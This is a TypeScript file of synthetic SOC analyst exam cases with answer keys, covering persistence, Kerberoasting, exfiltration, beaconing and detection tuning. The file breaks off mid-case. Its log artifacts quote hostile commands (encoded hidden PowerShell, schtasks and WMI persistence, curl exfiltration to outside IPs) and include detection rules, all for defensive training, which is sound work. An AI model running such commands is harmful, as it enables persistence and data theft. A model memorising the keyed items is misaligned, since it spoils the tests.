// ============================================================
// BlueTeamDeck SOC Simulator — v156 investigation case banks (level-based exams)
//
// The v156 exam program: every certification is HARD AT ITS LEVEL.
// The tier gates keep their tier (L1/L2/L3); the multi-level courses
// (NET-401 spans L1→L3, CLOUD/DET/CTI span L2→L3) offer a LEVEL
// CHOICE, and the L2/L3 pitches carry a HEAVIER investigation part
// — because the real world is hands-on, not recall.
//
// This file adds the new case sets (all synthetic training data,
// same contract as academy-exam-investigations.ts: scenario +
// labeled evidence artifacts, no grading data inside the caseFile):
//   INV_MEDIUM_PLUS  +5 L2-depth cases for the SOC-201 gate (10→15)
//   INV_HARD_PLUS    +5 L3-depth cases for the SOC-301 gate (10→15)
//   INV_WIRE_L1      10 L1-pitched recognition/escalation cases (NET@L1)
//   INV_WIRE_L2X     +5 L2 wire-investigation cases (NET@L2)
//   INV_WIRE_L3X     +5 L3 deep wire cases (NET@L3)
//   INV_CLOUD_L2X / INV_CLOUD_L3X   (+5 / +5) CLOUD-401 per level
//   INV_DET_L2X   / INV_DET_L3X     (+5 / +5) DET-401 per level
//   INV_CTI_L2X   / INV_CTI_L3X     (+5 / +5) CTI-401 per level
// ============================================================
import type { ExamQuestion } from './academy-types'
import { stableShuffle } from './exam-balance'

/**
 * v156 balance: the hand-authored case sets carry their correct options
 * at a natural index (mostly 1) — the same convergence the exam banks
 * fix with balanceExam. Variant papers mix SMALL pools of these cases
 * with topic-filtered knowledge questions, so the shared-paper spread
 * needs the case sets pre-balanced the same way (deterministic seed =
 * entry id + question text; identical on server and client, stable
 * across restarts). balanceExam on the final paper then re-shuffles
 * the whole key, but pre-balancing the cases keeps intermediate
 * subsets (paper assembly) from inheriting the raw hand bias.
 */
function balanceCaseSet(id: string, cases: ExamQuestion[]): ExamQuestion[] {
  return cases.map((q) => {
    const order = stableShuffle([0, 1, 2, 3], `${id}|${q.q}`)
    return { ...q, options: order.map((i) => q.options[i]), answer: order.indexOf(q.answer) }
  })
}

// ---------------- L2 gate · SOC-201 (+5 investigation-depth cases) ----------------

const INV_MEDIUM_PLUS_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Persistence & Malware',
    q: 'The events below follow a phishing click-through. What is the persistence mechanism, and what must the sweep cover before this host is called clean?',
    options: [
      'There is no persistence — the malware only ran once; rebuild is unnecessary and a reboot clears it',
      'A scheduled task (\\Web\\Update\\OfficeUpdate) re-launches stage-two from %AppData%, and the WMI subscription survived the first cleanup attempt — a persistence sweep must cover tasks, run keys, services AND WMI subscriptions, then verify by absence of re-execution, not by deletion alone',
      'The malware persists only in browser cookies; clearing the browser is sufficient remediation',
      'Persistence is guaranteed absent because no new service install (7045) appears in the log excerpt',
    ],
    answer: 1,
    explain: 'Two independent persistence mechanisms are visible: a schtasks-created task under a masquerading path (\u201cWeb\\Update\u201d — nothing in a user profile is a Windows update) AND a WMI event-subscription pair (filter + consumer) — the second is the one that bites teams who cleaned only the visible task. The sweep set for \u201cprocess persistence\u201d on Windows is: run keys, scheduled tasks, services, WMI subscriptions; eradication is proven by a clean re-check interval, not by the deletion action itself.',
    caseFile: {
      scenario: 'Mail filter quarantined a loan-review attachment, but the user opened it 4 minutes earlier. You have the endpoint telemetry from click to now.',
      artifacts: [
        {
          label: 'Process + task telemetry, 09:41–09:52 UTC (synthetic training data)',
          kind: 'edr',
          content: [
            '09:41:22  EXCEL.EXE  ←  invoice-2841.xlsm  (macro execution, child spawned)',
            '09:41:24  cmd.exe   ←  powershell -nop -w hidden -enc SQBFAFgA...',
            '09:41:26  stage2.exe  →  %AppData%\\Roaming\\Micro\\Office\\stage2.exe',
            '09:44:02  schtasks.exe /Create /TN "Web\\Update\\OfficeUpdate" /SC MINUTE /MO 30',
            '            /TR "%AppData%\\Roaming\\Micro\\Office\\stage2.exe" /F',
            '09:52:10  (cleanup attempt 1)  task deleted by responder — schtasks /Delete',
            '09:53:44  stage2.exe  re-executed  parent: WmiPrvSE.exe   ← WMI consumer fired',
          ].join('\n'),
        },
        {
          label: 'WMI repository extract (synthetic training data)',
          kind: 'winevent',
          content: [
            'Filter   : SELECT * FROM __InstanceModificationEvent WITHIN 60',
            '           WHERE TargetInstance ISA \'Win32_PerfFormattedData_PerfOS_System\'',
            'Consumer : regsvr32.exe /s %AppData%\\Roaming\\Micro\\Office\\stage2.exe',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Timeline & Scoping',
    q: 'Three log sources tell the story of a compromised web server. Which timeline entry is the defensible FIRST fact of compromise, and why?',
    options: [
      'The EDR alert at 14:02 — alerts are always the first fact by definition',
      'The 13:58 webshell POST from 203.0.113.24 — the earliest event in the causal chain that the three sources corroborate; the 14:02 alert is downstream of it, and everything before 13:58 on this chain is exposure, not compromise',
      'The admin login at 13:12 — any admin activity during an incident window is the start of compromise',
      'The 14:06 egress spike — data movement is the true first indicator of compromise',
    ],
    answer: 1,
    explain: 'A first-fact timeline entry needs corroboration and causal position, not drama: the access-log POST to an unusual URI is the first event the other sources (EDR process spawn, auth log) then confirm. The 13:12 admin login is legitimate maintenance (corroborated by the change ticket), and the alert and exfil are effects, not causes. Scoping consequence: everything after 13:58 that touches this host or its credentials is in scope; nothing before it is proven.',
    caseFile: {
      scenario: 'www-prod-03 serves a pricing portal. EDR quarantined a file at 14:02; you pulled the three records that surround it.',
      artifacts: [
        {
          label: 'Web access log 13:55–14:00 (synthetic training data)',
          kind: 'other',
          content: [
            '13:55:41  203.0.113.24  POST /upload/handler.php     200  412  UA "python-requests/2.31"',
            '13:58:02  203.0.113.24  POST /assets/css.php        200  1289 UA "python-requests/2.31"',
            '14:01:57  198.51.100.7 GET  /assets/css.php         200  12   UA "Mozilla/5.0"',
          ].join('\n'),
        },
        {
          label: 'EDR telemetry (synthetic training data)',
          kind: 'edr',
          content: [
            '13:58:05  php-fpm child  →  /tmp/.ice  execution  (new file, no signer)',
            '14:02:11  EDR quarantine: /tmp/.ice  (behavior: encode + spawn)',
            '14:06:40  www-data  →  curl 185.220.101.34:443  (large payload, 412 MB)',
          ].join('\n'),
        },
        {
          label: 'Auth log excerpt (synthetic training data)',
          kind: 'linux',
          content: [
            '13:12:09  accepted  deploy@www-prod-03  from 10.20.4.11  (sudo: service nginx reload)',
            '13:58:03  accepted  www-data local  (php-fpm worker session)',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Identity Attacks',
    q: 'The domain-controller events below cluster around one service account. What happened, and what is the highest-value next check?',
    options: [
      'Normal service behavior — SPN accounts request tickets constantly; close the alert',
      'Kerberoasting: one workstation requested RC4 tickets for many SPN-bearing accounts; the next check is whether those accounts\u2019 secrets are crackable — pull the RC4 ticket requests per source host, then force rotation on SPN accounts with weak (long-lived, never-rotated) passwords',
      'A pass-the-hash attack against the domain admin group; reset krbtgt immediately',
      'Golden-ticket activity: the account in the events minted forged TGTs; rebuild the DC',
    ],
    answer: 1,
    explain: 'The signature is a single source requesting RC4 (0x17) TGS for many distinct SPN accounts at machine speed — that is Kerberoasting tooling harvesting crackable service tickets, not normal service chatter (services request tickets FROM hosts that use them, spread over time, and rarely RC4 with an unusual account sequence). Crackability depends on the service account password: old, never-rotated SPN accounts are the jackpot. krbtgt resets and DC rebuilds are the wrong play — no TGT forgery evidence exists here.',
    caseFile: {
      scenario: 'The "KERBEROS-ANOM" correlation rule fired on DC-01: a workstation requested service tickets for an unusual set of accounts in 90 seconds.',
      artifacts: [
        {
          label: 'DC-01 — 4769 events (TGS requested), 03:14 UTC (synthetic training data)',
          kind: 'winevent',
          content: [
            '03:14:01  svc-sql01   RC4  from WS-FIN-114   pre-auth: none',
            '03:14:03  svc-backup  RC4  from WS-FIN-114   pre-auth: none',
            '03:14:06  svc-print   RC4  from WS-FIN-114   pre-auth: none',
            '03:14:08  svc-intranet RC4  from WS-FIN-114  pre-auth: none',
            '03:14:11  svc-report  RC4  from WS-FIN-114   pre-auth: none',
            '03:14:14  svc-monitor RC4  from WS-FIN-114   pre-auth: none',
          ].join('\n'),
        },
        {
          label: 'Account context (synthetic training data)',
          kind: 'other',
          content: [
            'svc-backup  last password change: 611 days ago   SPN: backup/intranet.northwind',
            'svc-sql01   last password change: 402 days ago   SPN: MSSQLSvc/sql01:1433',
            'baseline: WS-FIN-114 authenticates to svc-sql01 daily; svc-backup/print/intranet/report/monitor — never',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Lateral Movement',
    q: 'Given the authentication pattern below, which scoping statement is correct, and what evidence gap must be closed first?',
    options: [
      'Scope is HQ-FIN-DB only — the database is where the data is; contain it and close the incident',
      'Scope is the breached workstation, HQ-FIN-DB, AND the service account\u2019s full reach — the pattern (interactive logon then database access from a NON-database host) means stolen interactive credentials; the first gap to close is what WS-HQ-217 did before 08:44, because that host supplied the credential that everything after depends on',
      'Scope is just the service account — disable it and the incident ends',
      'Scope cannot be stated from Type-3 logons alone; request full packet captures before any action',
    ],
    answer: 1,
    explain: 'The pivot is credential theft, not vulnerability exploitation: an interactive (Type 2) logon on WS-HQ-217 at 08:44 followed by HQ-FIN-DB authentications from that same workstation — which normally never talks to the database — is the moved credential. Scoping follows the credential\u2019s reach (every host accepting it, plus what ran on the workstation). The first evidence gap is upstream: how WS-HQ-217 fell (the pre-08:44 history on it decides whether you have one compromised host or a running intrusion chain).',
    caseFile: {
      scenario: 'A revenue-reporting job failed overnight; the service account it uses authenticated from a host it never uses.',
      artifacts: [
        {
          label: 'HQ-FIN-DB — 4624/4625 excerpt (synthetic training data)',
          kind: 'winevent',
          content: [
            '08:44:38  4624  svc-report  LogonType=3  from WS-HQ-217 (10.31.7.217)',
            '08:44:41  4625  svc-report  from WS-HQ-217  failure (wrong-time policy)',
            '08:44:43  4624  svc-report  LogonType=3  from WS-HQ-217',
            '08:46:02  5140  share \\\\HQ-FIN-DB\\finance$ accessed from WS-HQ-217',
          ].join('\n'),
        },
        {
          label: 'WS-HQ-217 — local logon + process context (synthetic training data)',
          kind: 'edr',
          content: [
            '08:43:11  4624  LogonType=2  (interactive)  nw\\j.mensah  — helpdesk session',
            '08:44:02  4688  cmd.exe  ←  explorer.exe   "runas /user:nw\\svc-report cmd"',
            '08:44:36  4688  cmd.exe (as svc-report)  →  net use \\\\HQ-FIN-DB\\finance$',
          ].join('\n'),
        },
        {
          label: 'Baseline note (synthetic training data)',
          kind: 'other',
          content: 'svc-report authenticates ONLY from HQ-APP-04 (scheduled job, 02:00 daily). WS-HQ-217 has never authenticated as svc-report before this event.',
        },
      ],
    },
  },
  {
    topic: 'Investigation — Response Decisions',
    q: 'Exfil is actively running. Which containment call is correct, and why does the runner-up choice lose?',
    options: [
      'Immediately power off SRV-DATA-02 — with the transfer dead, no more data leaves, and volatile evidence can be collected later',
      'Isolate at the network layer (VLAN quarantine / security-group change), keeping the host alive: the transfer stops, the process state, memory and the C2 session stay collectible, and forensics can image before any rebuild — power-off destroys exactly the evidence that names the data, volume and destination',
      'Leave the host online and monitor passively to measure total exfil volume first — understanding is worth the extra loss',
      'Revoke the service account credentials and take no network action — credential revocation alone stops a file transfer',
    ],
    answer: 1,
    explain: 'Network isolation is the evidence-preserving kill switch for active exfiltration: the channel dies while RAM (file handles, the staged archive, session keys) survives. Power-off trades the volatile evidence — the one thing that establishes what actually left — for seconds of speed; passive watching donates more data to the adversary; and credential revocation alone does not interrupt an already-established transfer. Isolation also arms the follow-up questions with the host intact: what staged the archive, and where else those credentials authenticated.',
    caseFile: {
      scenario: 'NetFlow shows SRV-DATA-02 mid-transfer to a fresh domain; the EDR shows the moving process still running.',
      artifacts: [
        {
          label: 'NetFlow export, 17:12–17:16 UTC (synthetic training data)',
          kind: 'netflow',
          content: [
            '17:12:40  SRV-DATA-02 → 198.51.100.77:443  1.2 GB  duration 00:00:58',
            '17:13:41  SRV-DATA-02 → 198.51.100.77:443  1.4 GB  duration 00:01:02',
            '17:14:44  SRV-DATA-02 → 198.51.100.77:443  1.3 GB  duration 00:00:55   ← ACTIVE',
            'whois: 198.51.100.77 → domain registered 11 days ago',
          ].join('\n'),
        },
        {
          label: 'EDR process view (synthetic training data)',
          kind: 'edr',
          content: [
            '17:10:12  rar.exe (signed)  ←  cmd.exe   args: a -hp:… archive staging (finance-share)',
            '17:12:33  curl.exe  ←  cmd.exe   →  198.51.100.77:443  (running, 3rd child)',
            'note: curl spawned from a cmd whose parent is the same chain as rar — one operator session',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- L3 gate · SOC-301 (+5 investigation-depth cases) ----------------

const INV_HARD_PLUS_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Hunt Analysis',
    q: 'The hunt query below returned this anomaly. What does the telemetry actually establish, and what does the hunt NOT prove?',
    options: [
      'It proves credential theft — LSASS access with 0x1010 is conclusive by itself; open a P1 incident',
      'It establishes that 3 endpoints ran processes whose memory access pattern against lsass.exe matches credential-dumping tooling; it does NOT prove theft — access masks can be opened by legitimate software, so each host needs process lineage and the module path checked before severity is set. The hunt\u2019s job is to find candidates, and the finding names the next query, not the verdict',
      'It proves nothing because Sysmon EID 10 is unreliable; discard the finding',
      'It proves a ransomware precursor; isolate all three hosts immediately and skip validation',
    ],
    answer: 1,
    explain: 'A hunt finding is a hypothesis with evidence, not a verdict: grantedAccess 0x1010 on lsass is the pattern credential-dumping tools use, but AV scans and some management agents open similar access — the discipline is pivot-then-validate (process lineage, signed path, module list per host) before severity. The honest output of this hunt is 3 validated/invalidated candidates, plus the coverage insight: the pattern-recognition step that separates tools from noise is exactly where a detection rule belongs if validation repeats.',
    caseFile: {
      scenario: 'Enterprise hunt: LSASS memory-access anomalies over 24h. The KQL returned three hosts; you have the raw rows and the hunt context.',
      artifacts: [
        {
          label: 'Hunt result rows (synthetic training data)',
          kind: 'query',
          content: [
            'DeviceName         Process             GrantedAccess  Signature',
            'WS-SALES-07        unknown.exe         0x1010         unsigned',
            'WS-SALES-12        SecScanHost.exe     0x1010         signed (in-house)',
            'SRV-HR-01          unknown.exe         0x1010         unsigned',
            'match rate: 3 hosts of 1,940 queried (0.15%)',
          ].join('\n'),
        },
        {
          label: 'Hunt query (synthetic training data)',
          kind: 'query',
          content: [
            'DeviceProcessEvents',
            '| where Timestamp > ago(24h)',
            '| where ProcessName in~ ("unknown.exe", "SecScanHost.exe")',
            '| where ProcessId in ((DeviceImageLoadEvents | where FileName =~ "lsass.exe"',
            '    | where GrantedAccess == 0x1010 | distinct ProcessId))',
            '| project Timestamp, DeviceName, ProcessName, AccountName',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Detection Tuning',
    q: 'A process-creation rule fires 400×/day for four days. What is the correct root-cause read and the right fix?',
    options: [
      'The rule is bad — delete it; volume is proof of low quality',
      'The burst is a legitimate change: a nightly backup agent (backup.exe, signed, one host cluster) invokes cmd.exe with a pattern the rule treats as suspicious. The right fix is an evidence-scoped exclusion (process path + signer + host group) with the rule intact — not deleting the rule, and not a global quiet-period that would blind the same logic to real LOLBin abuse elsewhere',
      'Raise the severity of every firing so analysts prioritize them faster',
      'Turn off the rule overnight only; daytime coverage is unaffected by the change',
    ],
    answer: 1,
    explain: 'Tuning starts with attribution of the population, not with the mute button: the per-host/day distribution (all fires on the backup cluster, all from a signed binary) is a benign population that the rule\u2019s generic "cmd.exe spawned by unusual parent" logic cannot distinguish from LOLBin abuse. The surgical fix is an exclusion bound to the evidence (that signer + that host role), so the rule keeps its teeth elsewhere. Deletion trades one false-positive class for a real detection gap; the severity and quiet-period options treat symptoms.',
    caseFile: {
      scenario: 'Rule "suspicious cmd.exe parent" went from 2/day to 400/day on Monday. You pulled the firing analytics before touching the rule.',
      artifacts: [
        {
          label: 'Rule firing distribution, last 4 days (synthetic training data)',
          kind: 'other',
          content: [
            'day    fires   distinct hosts   top parent → child',
            'Fri     2        2               user-initiated',
            'Mon   412       11 (backup-VLAN)  backup.exe → cmd.exe /c vssadmin list writers',
            'Tue   401       11 (backup-VLAN)  same pattern',
            'Wed   396       11 (backup-VLAN)  same pattern',
            'signer: backup.exe → "Cirro Data Systems" (trusted, 9 years)',
          ].join('\n'),
        },
        {
          label: 'Rule source (synthetic training data)',
          kind: 'rule',
          content: [
            'process_creation_win_cmd_susp_parent:',
            '  selection: { ParentImage|endswith: [\'backup.exe\',\'hrtool.exe\'],',
            '               Image|endswith: \'cmd.exe\' }',
            '  condition: selection',
            'history: authored for hrtool.exe → cmd -enc abuse; never scoped by signer or host role',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Query Craft',
    q: 'The hunt query returns zero rows against data that demonstrably exists. What is the bug?',
    options: [
      'The query is correct and the events genuinely are absent — the "demonstrably exists" evidence is stale',
      'The join key mismatch: DeviceEvents uses ProcessId as a hex string (0x1a4c) while the subquery emits decimal (6732), so the inner join discards every row; the fix is normalizing the join key (tostring/toint on both sides) — and the deeper lesson is that a zero-row result with known-present data is a JOIN/CAST bug until proven otherwise',
      'The time window is wrong — 24h is too short; extend to 30 days and the rows will appear',
      'The project clause names columns that do not exist, and KQL silently drops the whole result set',
    ],
    answer: 1,
    explain: 'Zero rows on known-present data indicts the plumbing, not the world: here the join column carries the same value in two representations (hex with the 0x prefix vs decimal), and the equality join silently drops everything — a silent-failure mode that no query error surfaces. The craft lesson: validate the join keys by sampling both sides first (project the raw values side by side), then normalize casts, then re-run. Extending the window only adds noise; the columns in the project clause exist.',
    caseFile: {
      scenario: 'The detection engineer swears the endpoint logged the exact process; the query says otherwise. You have the query and both sides of the data.',
      artifacts: [
        {
          label: 'The hunt query (synthetic training data)',
          kind: 'query',
          content: [
            'let suspect = DeviceProcessEvents',
            '  | where FileName =~ "rclone.exe" | distinct ProcessId;',
            'DeviceEvents',
            '  | where ProcessId in (suspect) and ActionType =~ "ProcessCreated"',
            '// returns 0 rows',
          ].join('\n'),
        },
        {
          label: 'Raw rows, both tables (synthetic training data)',
          kind: 'query',
          content: [
            'DeviceProcessEvents: FileName=rclone.exe  ProcessId="0x1a4c"  Timestamp=02:14 UTC',
            'DeviceEvents:        ActionType=ProcessCreated  ProcessId=6732  Timestamp=02:14 UTC',
            'sanity check: 0x1a4c == 6732',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Coverage Gaps',
    q: 'You have the coverage matrix and the telemetry inventory below. Which detection gap should be closed FIRST, and on what basis?',
    options: [
      'Close the phishing gap first — email is the most common initial access vector regardless of telemetry state',
      'Close the Create Remote Thread (T1055) gap first: the technique is actively exploited in your sector per the intel feed, the telemetry (Sysmon EID 8) is ALREADY collected and just lacks a rule — impact × readiness makes it the cheapest high-value closure. The credential-dumping gap ranks second because its telemetry needs a source stand-up (a project, not a rule) first',
      'Close the credential-dumping gap first because it has the higher severity score in the matrix',
      'Close all gaps simultaneously — parallel work is always faster in detection programs',
    ],
    answer: 1,
    explain: 'Gap priority is a two-axis call, not a severity lookup: threat activity (is the technique being used against peers?) × implementation cost (is the telemetry already flowing?). T1055 wins because the intel feed shows active use and Sysmon EID 8 is already ingested — the gap is a content gap, closable in days. The T1003 credential-dumping gap is real but its missing prerequisite (ETW coverage) makes it a weeks-long project with dependencies. The phishing "gap" is actually covered; and "do everything at once" is how nothing ships.',
    caseFile: {
      scenario: 'Quarterly coverage review. The matrix shows two red cells; the telemetry inventory and the intel feed disagree about which matters.',
      artifacts: [
        {
          label: 'Coverage matrix excerpt (synthetic training data)',
          kind: 'other',
          content: [
            'technique            rules   last exercised   status',
            'T1566 Phishing       4       12 days ago     covered',
            'T1055 Process Inject 0       never           GAP (red)',
            'T1003 OS Cred Dump   0       never           GAP (red)',
          ].join('\n'),
        },
        {
          label: 'Telemetry inventory + intel context (synthetic training data)',
          kind: 'other',
          content: [
            'Sysmon EID 8 (CreateRemoteThread): collected from all 1,940 endpoints, 99.2% parse rate',
            'ETW process-memory providers: NOT collected (would need agent change + approval)',
            'intel feed: T1055 used in 3 of last 4 sector intrusions; T1003 in 1',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Rule Review',
    q: 'Reviewing a Sigma rule before promotion: the sample events below DID NOT fire it. What is the defect?',
    options: [
      'No defect — the events are a different technique and the rule is correctly silent',
      'The field mismatch: the rule matches on CommandLine containing "-enc" but the real events carry the encoded-command alias "-e" (and the longer "-encodedcommand" on some hosts) — the selection needs a wildcard list covering all aliases, which is exactly what the test events were showing. A rule that misses a documented alias of its own technique is a coverage hole that promotion would freeze in place',
      'The rule\u2019s condition is inverted and fires on the absence of the pattern; flip it',
      'The severity is too low for the events to register in the pipeline; raise it to high',
    ],
    answer: 1,
    explain: 'The review discipline is: test events that SHOULD match must match. PowerShell accepts at least three spellings of the encoded-command switch — -e, -enc, -encodedcommand — and attackers pick freely; a CommandLine filter on one spelling detects the careless only. The fix is the alias set (plus a case-insensitive contains), validated by the same events before promotion. This is why rule promotion requires a golden set: the miss is visible only because the test events existed at all.',
    caseFile: {
      scenario: 'Pre-promotion review for a Sigma rule on encoded PowerShell. The CI golden set says two real-capture events failed to match.',
      artifacts: [
        {
          label: 'The Sigma rule (synthetic training data)',
          kind: 'rule',
          content: [
            'title: Suspicious Encoded PowerShell Command Line',
            'detection:',
            '  selection:',
            '    CommandLine|contains: "-enc "',
            '  condition: selection',
            'logsource: product: windows  category: process_creation',
          ].join('\n'),
        },
        {
          label: 'Golden-set events (real-shape, synthetic) that failed to match',
          kind: 'winevent',
          content: [
            'Event 1: powershell.exe -NoP -e JABjAGwA... (47 chars, base64)',
            'Event 2: powershell.exe -encodedcommand SQBFAFgA... (base64, longer)',
            'expected: both events match the rule\u2019s intent (encoded PowerShell)',
            'result:   neither fired — CommandLine contains "-e" / "-encodedcommand", not "-enc"',
          ].join('\n'),
        },
      ],
    },
  },
]

// ---------------- NET-401 @ L1 — 10 recognition/escalation cases ----------------
// The L1 pitch: read real wire evidence, make the on-shift call — escalate with
// the right priority, or close honestly. No deep analysis required at this level.

const INV_WIRE_L1_RAW: ExamQuestion[] = [
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The proxy log below shows one workstation\u2019s outbound HTTPS pattern. As the L1 on shift, what is the correct call?',
    options: [
      'Close the alert — HTTPS to a CDN is normal browsing behavior for any workstation',
      'Escalate as suspected C2 beaconing: the connections are too regular (every 60s ±2s, same destination, tiny fixed-size requests) for human browsing; humans click irregularly, beacons tick. Note the cadence and destination in the escalation, and let L2 confirm — do not over-claim compromise in the ticket',
      'Escalate as critical ransomware — regular outbound traffic means encryption is running',
      'Block the destination IP yourself and close the ticket without notifying anyone',
    ],
    answer: 1,
    explain: 'Machine-regular cadence is the L1 tell that separates beacon-shaped traffic from browsing: humans are bursty, software is metronomic. The correct L1 action is escalation with the observed facts (cadence, destination, volume) — the correct LEVEL is "suspected C2, needs L2 confirmation," not a claimed compromise. Blocking unilaterally without an L2 path breaks evidence and coordination; and there is no ransomware indicator in this log at all.',
    caseFile: {
      scenario: 'The overnight correlation alert fired on WS-OPS-19: "regular outbound HTTPS". You have the proxy excerpt.',
      artifacts: [
        {
          label: 'Proxy log excerpt, 03:00–03:06 UTC (synthetic training data)',
          kind: 'proxy',
          content: [
            '03:00:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:01:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:02:11  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:03:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:04:11  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
            '03:05:12  WS-OPS-19  CONNECT cdn-stats-coll.net:443  289 bytes  200',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'The firewall log below shows one internal host failing to reach one external host over and over. What is the right L1 read?',
    options: [
      'Normal background internet noise — failed connections to random IPs are constant and harmless',
      'Escalate as suspected command-and-control failure: an internal host repeatedly attempting the SAME unreachable external IP at fixed intervals, while all other internet access works, is a beacon whose C2 server is down/blocked. The host is likely already compromised and is now "calling home" with no answer. Escalate with host + IP + interval; L2 owns what happens next',
      'The firewall is broken — a device sending retries means the firewall is dropping legitimate traffic; escalate to network engineering as an outage',
      'Ignore it because the connections are BLOCKED — since the policy denies them, no risk exists',
    ],
    answer: 1,
    explain: 'A single destination, tried repeatedly on a timer, from a host whose other traffic is healthy, is the classic "orphaned implant" picture: the malware is running, its C2 is gone, and it retries on schedule. Blocking already happened — the risk is not the outbound packet, it is the infected host making it. "Denied means safe" is the trap: the deny did not clean the host. The L1 call is escalate-with-facts, and the fact set is exactly: who, where, how often.',
    caseFile: {
      scenario: 'You are watching the deny log during a quiet shift. One entry dominates.',
      artifacts: [
        {
          label: 'Firewall deny log, 22:00–22:10 UTC (synthetic training data)',
          kind: 'firewall',
          content: [
            '22:00:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 1)',
            '22:02:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 2)',
            '22:04:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 3)',
            '22:06:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 4)',
            '22:08:41  DENY  TCP  WS-ACCT-04 → 185.199.110.153:8443  (attempt 5)',
            'context: WS-ACCT-04 other internet access — normal volume, normal destinations',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'DNS logs below show thousands of unique subdomains under one parent domain, from one host. What is the correct L1 disposition?',
    options: [
      'It is just CDN behavior — CDNs use many subdomains; close the alert',
      'Escalate as suspected DNS tunneling or data exfiltration: thousands of unique, random-looking subdomain labels under one domain is far outside normal resolver behavior — either the host is exfiltrating data through DNS queries or smuggling C2. Record the query count, parent domain and host, and escalate; L2 confirms with the packet side',
      'Escalate as a DDoS attack the company is receiving — many DNS names means someone is attacking the DNS server',
      'Restart the DNS resolver on the host — this clears the cache and the problem',
    ],
    answer: 1,
    explain: 'The volume-and-randomness signature is the point: CDNs reuse stable, meaningful labels; tunneling frameworks generate thousands of encoded labels (the data rides IN the subdomain name). The L1 judgment is the recognition — "resolver behavior that no human application produces" — plus honest scope (one host, one parent domain) and hand-off. It is outbound anomalous behavior from an internal host, not an inbound attack, and a resolver restart changes nothing about the client generating the queries.',
    caseFile: {
      scenario: 'The "DNS volume anomaly" dashboard tile turned red at 06:10. You pulled the resolver query log.',
      artifacts: [
        {
          label: 'Resolver query log, 06:04–06:10 UTC (synthetic training data)',
          kind: 'dns',
          content: [
            '06:04:02  10.44.2.31  A?  8f3a91.mm-stats-net.com        NXDOMAIN',
            '06:04:04  10.44.2.31  A?  c17d42.mm-stats-net.com        NXDOMAIN',
            '06:04:06  10.44.2.31  A?  0e9b88.mm-stats-net.com        NXDOMAIN',
            'queries: 2,412 in 6 minutes (normal host: 30–80/hour)',
            'distinct labels: all random hex, 6 chars, single parent domain',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Triage Decisions',
    q: 'The firewall deny log shows an internal host scanning many OTHER internal hosts. What is the correct L1 read and routing?',
    options: [
      'This is a critical external intrusion — the attacker has breached the network; escalate to incident response immediately as P1',
      'First suspect the approved vulnerability scanner: check the source against the scanning asset list and the change calendar BEFORE escalating — a full internal scan from an unlisted host is still escalated, but a scheduled scan mis-listed is a routing fix, not an incident. If neither checks out, escalate as suspected internal reconnaissance',
      'Close it — internal traffic between internal hosts is trusted by definition',
      'Disable the switch port of the SOURCE host permanently and file the ticket for next week',
    ],
    answer: 1,
    explain: 'Internal port-sweep patterns have a dominant benign explanation (the authorized scanner) and a serious malicious one (post-compromise reconnaissance); the L1 discipline is to check the benign explanation first against real records — the scan calendar and the asset list — because that check costs one minute and correctly routes the alert either way. Trusting "internal = safe" is exactly the assumption internal reconnaissance exploits; and permanent port-off without triage destroys both access and evidence.',
    caseFile: {
      scenario: 'The correlation rule "internal sweep" fired on the 10.20.0.0/16 range at 01:20.',
      artifacts: [
        {
          label: 'Firewall deny log, 01:20–01:24 UTC (synthetic training data)',
          kind: 'firewall',
          content: [
            '01:20:11  DENY  10.20.4.9 → 10.20.7.1:445   (host 1 of sweep)',
            '01:20:12  DENY  10.20.4.9 → 10.20.7.2:445',
            '01:20:13  DENY  10.20.4.9 → 10.20.7.3:445',
            'pattern: sequential /16 sweep, ports 445/139/3389, ~1 host/sec',
            'asset list check: 10.20.4.9 = scan-vault-01? calendar: no scan scheduled tonight',
          ].join('\n'),
        },
      ],
    },
  },
  {
    topic: 'Investigation — Packet Evidence',
    q: 'One host\u2019s NetFlow below shows a 3 GB upload at 03:00 to a file-sync domain nobody in that department uses. What is the correct L1 call?',
    options: [
      'Backup traffic — nightly large transfers are scheduled; close as expected',
      'Escalate as suspected data exfiltration: the volume (3 GB), the hour (03:00), and the destination (a personal file-sync service with no business use for that department) together warrant an L2 look — the single fact that makes it suspicious is business-fit, not just size. Note the host, volume, destination and time in the escalation',
      'The user probably uploaded holiday photos — human-scale judgment says close it',
      'It is a Windows update download; downloads are always large and overnight',
    ],
    answer: 1,
    explain: 'Volume alone is never the finding — 3 GB overnight is indistinguishable from a backup; what makes the pattern reportable is FIT: a destination with no business relationship to the owner of the data. The L1 craft is capturing that reasoning in the ticket (host, volume, destination, business-fit argument) so L2 inherits a hypothesis, not a hunch. Also note the direction: this is UPLOAD (egress), not the update-download pattern.',
    caseFile: {
      scenario: 'The daily NetFlow digest flagged "top talker" on the finance VLAN.',
      artifacts: [
        {
          label: 'NetFlow digest, finance VLAN (synthetic training data)',
          kind: 'netflow',
          content: [
            '03:02:11  WS-FIN-12 → 162.244.80.2:443  3.1 GB  UP  duration 41 min  domain: filestash.io',
